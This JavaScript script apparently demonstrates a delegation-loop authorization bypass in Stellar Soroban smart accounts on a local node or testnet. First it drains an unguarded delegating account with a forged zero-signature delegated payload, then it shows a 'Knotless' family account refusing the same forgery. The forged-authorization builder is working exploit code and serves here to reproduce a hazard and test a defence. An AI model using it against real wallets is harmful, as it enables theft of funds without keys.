// The Loop Lab on a real node.
//
// 1. A delegating account with no loop guard (the shape of soroban-sdk's
//    ModularAccount example) and a stock OpenZeppelin smart account that
//    lists it as a `Delegated` signer. A thief with no key drains it.
// 2. A Knotless family account refuses that same OpenZeppelin wallet, at the
//    door and in any authorization that names it.
//
//   node loop-lab.mjs            local quickstart node
//   KNOTLESS_NETWORK=testnet node loop-lab.mjs
import { Keypair, nativeToScVal, Operation, xdr } from "@stellar/stellar-sdk";
import {
  addr, balance, connect, deploy, fundedKeypair, nativeToken, read, send, sendWithAuth,
  transferOp, upload, XLM, xlm,
} from "./lib/stellar.mjs";
import { ed25519Signer, familyApproval, familyArgs, FAMILY_ERRORS } from "./lib/knotless.mjs";
import { buildWithDelegatesEntry, inspectAuthEntry } from "@stellar/stellar-sdk";

const KNOTLESS = new URL("../target/wasm32v1-none/release/", import.meta.url).pathname;
const LAB = new URL("../loop-lab/target/wasm32v1-none/release/", import.meta.url).pathname;
const net = await connect();
console.log(`network: ${net.name}`);

const payer = await fundedKeypair(net);
const thief = await fundedKeypair(net); // pays its own fee; holds no key of the victim
const token = await nativeToken(net, payer);
const sym = (s) => xdr.ScVal.scvSymbol(s);
const delegated = (a) => xdr.ScVal.scvVec([sym("Delegated"), addr(a)]);

// --- 1. No guard: drained with zero signatures ---
const naiveCode = await upload(net, payer, `${LAB}loop_lab_naive_delegator.wasm`);
const ozCode = await upload(net, payer, `${LAB}loop_lab_oz_wallet.wasm`);
const victim = await deploy(net, payer, naiveCode, [xdr.ScVal.scvVec([])]);
const oz = await deploy(net, payer, ozCode, [xdr.ScVal.scvVec([delegated(victim)])]);
await send(net, payer, Operation.invokeContractFunction({ contract: victim, function: "add_signer_unchecked", args: [addr(oz)] }));
await send(net, payer, transferOp(token, payer.publicKey(), victim, 100n * XLM));
console.log(`victim ${victim} holds ${xlm(await balance(net, payer, token, victim))}`);
console.log(`OpenZeppelin wallet ${oz} lists the victim as Delegated; the victim delegates to it`);

// The OpenZeppelin "signature": Delegated(victim) with empty bytes, rule 0.
const ozPayload = xdr.ScVal.scvMap([
  new xdr.ScMapEntry({ key: sym("context_rule_ids"), val: xdr.ScVal.scvVec([xdr.ScVal.scvU32(0)]) }),
  new xdr.ScMapEntry({ key: sym("signers"), val: xdr.ScVal.scvMap([
    new xdr.ScMapEntry({ key: delegated(victim), val: xdr.ScVal.scvBytes(Buffer.alloc(0)) }),
  ]) }),
]);
const zeroSignatureApproval = (account, via) => async (entries, until) =>
  entries.map((entry) => inspectAuthEntry(entry).address !== account ? entry
    : buildWithDelegatesEntry({ entry, validUntilLedgerSeq: until, delegates: [{ address: via, signature: ozPayload }] }));

const before = await balance(net, payer, token, thief.publicKey());
let drained;
try {
  const res = await sendWithAuth(net, thief, transferOp(token, victim, thief.publicKey(), 100n * XLM), zeroSignatureApproval(victim, oz));
  drained = `DRAINED with zero signatures${net.explorer ? ` ${net.explorer("tx", res.hash)}` : ""}`;
} catch (e) {
  drained = `refused (${e.message})`;
}
const gained = (await balance(net, payer, token, thief.publicKey())) - before;
console.log(`no guard:  ${drained}; thief +${xlm(gained)} (less fees), victim left ${xlm(await balance(net, payer, token, victim))}`);

// --- 2. Knotless: the same wallet is refused ---
const walletCode = await upload(net, payer, `${KNOTLESS}knotless_member_wallet.wasm`);
const familyCode = await upload(net, payer, `${KNOTLESS}knotless_family.wasm`);
const momKey = Keypair.random();
const mom = await deploy(net, payer, walletCode, [ed25519Signer(momKey)]);
const family = await deploy(net, payer, familyCode, familyArgs({
  members: [mom], threshold: 1, soloLimits: { [token]: 100n * XLM }, windowSecs: 86_400n, leafCodes: [walletCode],
}));
await send(net, payer, transferOp(token, payer.publicKey(), family, 100n * XLM));

const verdict = async (fn) => {
  try { await fn(); return "accepted"; } catch (e) {
    const code = e.message.match(/Error\(Contract, #(\d+)\)/)?.[1];
    return `refused (${code ? FAMILY_ERRORS[code] : e.message})`;
  }
};
console.log(`Knotless:  check_wallet(OpenZeppelin wallet) -> ${await verdict(() => read(net, payer, family, "check_wallet", [addr(oz)]))}`);
console.log(`Knotless:  a family founded with it -> ${await verdict(() => deploy(net, payer, familyCode, familyArgs({
  members: [oz], threshold: 1, soloLimits: {}, windowSecs: 86_400n, leafCodes: [walletCode] })))}`);
console.log(`Knotless:  thief's zero-signature authorization -> ${await verdict(() =>
  sendWithAuth(net, thief, transferOp(token, family, thief.publicKey(), 100n * XLM), zeroSignatureApproval(family, oz)))}`);
console.log(`Knotless:  Mom's real approval -> ${await verdict(() =>
  sendWithAuth(net, payer, transferOp(token, family, thief.publicKey(), 1n * XLM), familyApproval(net, family, [{ wallet: mom, keypair: momKey }])))}`);
console.log(`family still holds ${xlm(await balance(net, payer, token, family))}`);
const ok = drained.startsWith("DRAINED") && (await balance(net, payer, token, family)) === 99n * XLM;
console.log(ok ? "LOOP LAB: hazard reproduced; Knotless refused it" : "LOOP LAB: unexpected result");
process.exit(ok ? 0 : 1);
